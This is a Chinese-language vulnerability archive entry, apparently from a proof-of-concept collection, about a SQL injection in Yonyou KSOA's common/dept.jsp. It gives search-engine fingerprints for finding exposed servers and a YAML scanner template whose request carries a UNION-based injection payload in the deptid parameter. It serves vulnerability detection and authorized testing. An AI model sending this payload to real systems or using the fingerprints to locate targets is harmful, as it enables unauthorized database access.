---
title: 'yonyou-ksoa-dept-sqli: 用友时空 KSOA common/dept.jsp SQL 注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: 用友时空KSOA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-ksoa-dept-sqli.yaml
biupoc_url: https://poc.biu.life/ti/DGT9yzVGlFyxskBxJSAtJswhKSLD4fGFz37MJMuG5KdchXoy-FOQ-IgOZf5x41DrQGVwJ72OFTJKKPOoR8yhNoq6saWfcoeJEvLoa4vn81TlobACHpM4dSuh159ZW-tyug
references:
- https://zhuanlan.zhihu.com/p/658151338
- https://www.cnblogs.com/pursue-security/p/17775843.html
- https://blog.csdn.net/xiaofengdada/article/details/133418835
- https://blog.csdn.net/weixin_43981050/article/details/133267444
- https://mygit.osfipin.com/release/136981534
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/yonyou/yonyou-ksoa-queryservice-sqli.yaml
---

# yonyou-ksoa-dept-sqli: 用友时空 KSOA common/dept.jsp SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/DGT9yzVGlFyxskBxJSAtJswhKSLD4fGFz37MJMuG5KdchXoy-FOQ-IgOZf5x41DrQGVwJ72OFTJKKPOoR8yhNoq6saWfcoeJEvLoa4vn81TlobACHpM4dSuh159ZW-tyug) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：用友时空KSOA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Fofa: app="用友-时空KSOA"ZoomEye: app:"用友时空KSOA"

## PoC

```yaml
id: yonyou-ksoa-dept-sqli

info:
  name: 用友时空 KSOA common/dept.jsp SQL 注入漏洞
  author: zan8in
  severity: high
  verified: true
  description: |-
    Fofa: app="用友-时空KSOA"
    ZoomEye: app:"用友时空KSOA"
  reference:
    - https://mp.weixin.qq.com/s/I6aG2vFIi5nbVZfuVNpyDw
  tags: yonyou,ksoa,sqli
  created: 2023/12/09

rules:
  r0:
    request:
      method: GET
      path: /common/dept.jsp?deptid=1' UNION ALL SELECT 60%2Csys.fn_sqlvarbasetostr(HASHBYTES('MD5'%2C'12345'))--+
    expression: response.status == 200 && response.body.bcontains(b'0x827ccb0eea8a706') 
expression: r0()
```

独立文件：[`pocs/2025/2025_yonyou-ksoa-dept-sqli-用友时空-ksoa-common-dept-jsp-sql-注入漏洞.yaml`](../../pocs/2025/2025_yonyou-ksoa-dept-sqli-用友时空-ksoa-common-dept-jsp-sql-注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-ksoa-dept-sqli.yaml
- https://zhuanlan.zhihu.com/p/658151338
- https://www.cnblogs.com/pursue-security/p/17775843.html
- https://blog.csdn.net/xiaofengdada/article/details/133418835
- https://blog.csdn.net/weixin_43981050/article/details/133267444
- https://mygit.osfipin.com/release/136981534
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/yonyou/yonyou-ksoa-queryservice-sqli.yaml
